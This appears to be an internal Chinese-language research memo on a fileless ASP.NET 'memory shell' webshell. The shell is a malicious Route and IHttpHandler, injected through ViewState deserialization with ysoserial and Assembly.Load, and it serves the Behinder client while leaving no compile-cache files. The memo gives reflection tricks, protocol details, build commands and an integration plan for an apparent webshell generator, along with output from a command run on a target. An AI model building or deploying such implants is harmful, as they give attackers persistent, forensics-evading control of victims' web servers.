# Route 型内存马调研：能否做到零落地？

> 日期：2026-12-02
> 结论：**能。** 已用官方客户端验证可用，且实测零编译缓存。
> 状态：POC 通过，**尚未集成进 nmg**。代码见 `nmg/poc/RouteShell.cs`。

---

## 1. 结论速览

| 注入形态 | 冰蝎可用 | 编译缓存落地 | 说明 |
|---|---|---|---|
| VPP 提供 aspx 源码（现状） | ✅ | ❌ 有 2 个文件 | 见上一份交接文档 §7.1 |
| **Route + IHttpHandler（本次 POC）** | ✅（id=-1） | **✅ 零新增** | 本文重点 |
| IHttpModule | 未验证 | 预计零 | 注册时机受阻，见 §5 |

**实测证据**（`Temporary ASP.NET Files` 前后快照 diff）：

```
访问 Route 内存马 3 次前后
before 607  after 607  NEW: 0
```

**官方客户端验证**（冰蝎 4.07 与 4.1，`transProtocolId=-1` GUI 默认模式）：

```
cryptor=LegacyCryptor
DO_CONNECT=true
RUNCMD={"msg":"iis apppool\\defaultapppool\r\n","status":"success"}
```

---

## 2. 为什么 Route 能避开编译

VPP 返回的是 **aspx 源码文本** → ASP.NET 必然交给 BuildManager 编译 → 写缓存。

Route 完全绕开这条路：

```
请求 /rt3/x.aspx
   ↓ UrlRoutingModule (HTTP 模块)
   ↓ RouteTable.Routes 里每个 RouteBase.GetRouteData()
       我们的 RtShell 匹配 -> 返回 RouteData(this, IRouteHandler)
   ↓ IRouteHandler.GetHttpHandler() -> 返回预编译好的 IHttpHandler
   ↓ handler.ProcessRequest(ctx)          ← 我们自己的代码，直接跑
```

**从头到尾没有"页面"，ASP.NET 没有东西可编译。** 代码是攻击机上编译好、
经 ViewState 反序列化 `Assembly.Load` 进内存的。

---

## 3. 关键实现点（踩过的坑全在这）

### 3.1 目标环境实测前提

- 目标是**纯 WebForms 站点**（无 MVC、无 URL 路由配置），但 IIS Integrated 模式下
  `UrlRoutingModule` 默认装载，`GetRouteData` **每次请求都会被调用**（已用探针日志证实）。
- 依赖 `System.Web.Routing.dll`，框架目录自带，无需部署。
- 注册方式：`RouteTable.Routes.Insert(0, new RtShell())`，插到最前优先匹配。

### 3.2 必须用 IHttpHandler，不能在 GetRouteData 里直接干活

`GetRouteData` 运行在 **PostResolveRequestCache** 阶段，此时 **Session 还没加载**
（实测 `HttpContext.Current.Session == null`），而冰蝎 `U` 从 `Session[0]` 取密钥。

**解法**：`GetRouteData` 只负责认领路径并返回 `RouteData(this, IRouteHandler)`；
真正的处理放在实现 `IRequiresSessionState` 的 `IHttpHandler`，它运行在
**ExecuteRequestHandler**（`AcquireRequestState` 之后），Session 已就绪。

### 3.3 冰蝎 `U` 硬依赖 `System.Web.UI.Page`（推翻早期判断）

`U.fillRequest(obj)` 里有：

```csharp
(Page)obj            // InvalidCastException if not a Page
```

**必须提供一个 Page 实例**。但这个 Page 不经过 BuildManager，所以不会触发编译。

构造要点：

```csharp
HttpContext saved = HttpContext.Current;
HttpContext.Current = null;      // Page ctor 会尝试解析页面树，必须临时清空
BarePage host = new BarePage();
HttpContext.Current = saved;
host.SetContext(ctx);
```

`SetContext` 需要反射塞三个字段（`Control` 上的 `Context` 属性只读）：

| 字段 | 类型 | 作用 |
|---|---|---|
| `Page._context` | `HttpContext` | 撑起 `Context` |
| `Page._response` | `HttpResponse` | `Page.get_Response()` 读它，否则抛「响应在此上下文中不可用」 |
| `Page._request` | `HttpRequest` | 对称 |

### 3.4 Page 宿主必须暴露 `Decrypt` / `Encrypt`

`U` 会反射宿主对象上的这两个方法（虚拟页时代由 aspx 页面提供）。
挂到 `BarePage` 上即可。

### 3.5 协议：id=-1 走 CBC 原始二进制

GUI「默认」= legacy `transProtocolId=-1`：AES-128-CBC/PKCS7、IV=key、**原始二进制**。
POC 里 `DecryptAny` 依次尝试 CBC/ECB 与两种 key，命中后记进 Session。

---

## 4. 未解决：id=28 仍不通

| 项 | 状态 |
|---|---|
| id=-1（GUI 默认） | ✅ 完全可用 |
| id=28（default_aes，Base64+AES-ECB） | ❌ `CryptographicException: 要解密的数据的长度无效` |

**失败栈**：

```
U.Decrypt(Byte[]) → U.fillParams() → U.init(Object) → U.Equals(Object)
```

注意异常来自 **`U` 自己的 `Decrypt`**，不是宿主的。

**根因分析**：`U.fillParams` 会再次 `BinaryRead` 读取请求体。我们的 `ProcessRequest`
为了先解密已经消费过一次 `Request.InputStream`；`HttpInputStream` 内部是
`(_offset, _length, _pos)` 窗口套在 `HttpRawUploadedContent` 上，被消费后无法简单复原。

**已试过、无效**：
- `req.InputStream.Position = 0`
- 反射重置 `HttpInputStream._offset=0 / _length=raw.Length / _pos=0`
- 替换 `_inputStream` 为 `MemoryStream`（类型不匹配：必须是 `HttpInputStream`）
- 写 `_rawContent`（类型是 `HttpRawUploadedContent`，不是 `byte[]`）

**下一步建议**：**不要在 `U` 运行前读流**。让 `U` 独占这次读取（它自己会
`U.Decrypt` + `fillParams` 双读），我们只在需要判断模式时才读；
或先按 id=-1 的方式直接交给 `U`，失败再走自解密分支。

> 实际影响有限：GUI 默认就是 id=-1，用户正常连接走的就是这条。

---

## 5. 顺带记录的 IHttpModule 路线（已证实受阻）

实测两个 POC（都失败），结论供参考，避免重复踩坑：

1. 直接 `new SomeModule().Init(app)` → 日志有 `Init called`，但订阅**只对当次请求的
   `HttpApplication` 实例**生效。
2. `HttpContext.Current.ApplicationInstance.BeginRequest += ...` → 同样不跨实例继承。

**原因**：`HttpApplication` 是按请求新建/池化的，事件订阅必须挂在每个实例的 `Init`
上，而那通常依赖 `web.config` 的 `<httpModules>`（要写文件）。

→ 这条路的难度在于"让每个新实例都自动挂上"，不是协议问题。

---

## 6. 集成进 nmg 的建议

POC 是单文件、无占位符的版本。集成方式：

1. 新建 `nmg/nmg/src/Templates/BehinderRouteTemplate.cs`，沿用
   `BehinderPageTemplate` 的占位符风格：
   `{{NAMESPACE}}` `{{CLASSNAME}}` `{{KEY}}` `{{PASSWORD}}` `{{MARKER}}`（触发器路径）
2. `GenerateOptions.cs`：允许 `--shell behinder --type route`，
   `--type vpp` 保留为 fallback（Route 依赖 `System.Web.Routing` 可用，低版本框架可能没有）
3. Roslyn 编译时需要引用 `System.Web.Routing.dll`
4. 测试：加一个"渲染后可编译"的回归测试（参考现有 `Page_RenderCompilesAsCSharp`）
5. 验证：两个官方客户端 id=-1 + 缓存目录 diff 为 0

---

## 7. 复现步骤（当前 POC）

```bash
# 1. 编译（csc 在框架目录）
cd nmg\poc
"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" -target:library ^
  -out:RouteShell.dll -r:System.Web.dll -r:System.Web.Routing.dll RouteShell.cs
```

安装与验证脚本见 `_rt`（本轮临时目录，已清理），思路同 VPP 版：
`Assembly.Load(module) + RunClassConstructor(typeof(RtShell))`，
ysoserial 的 `-c` 里需追加 `System.Web.Routing.dll`。

判断是否零落地：

```cmd
dir /a /s /b "%WINDIR%\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files"
```

比较访问前后差异，应为 0。
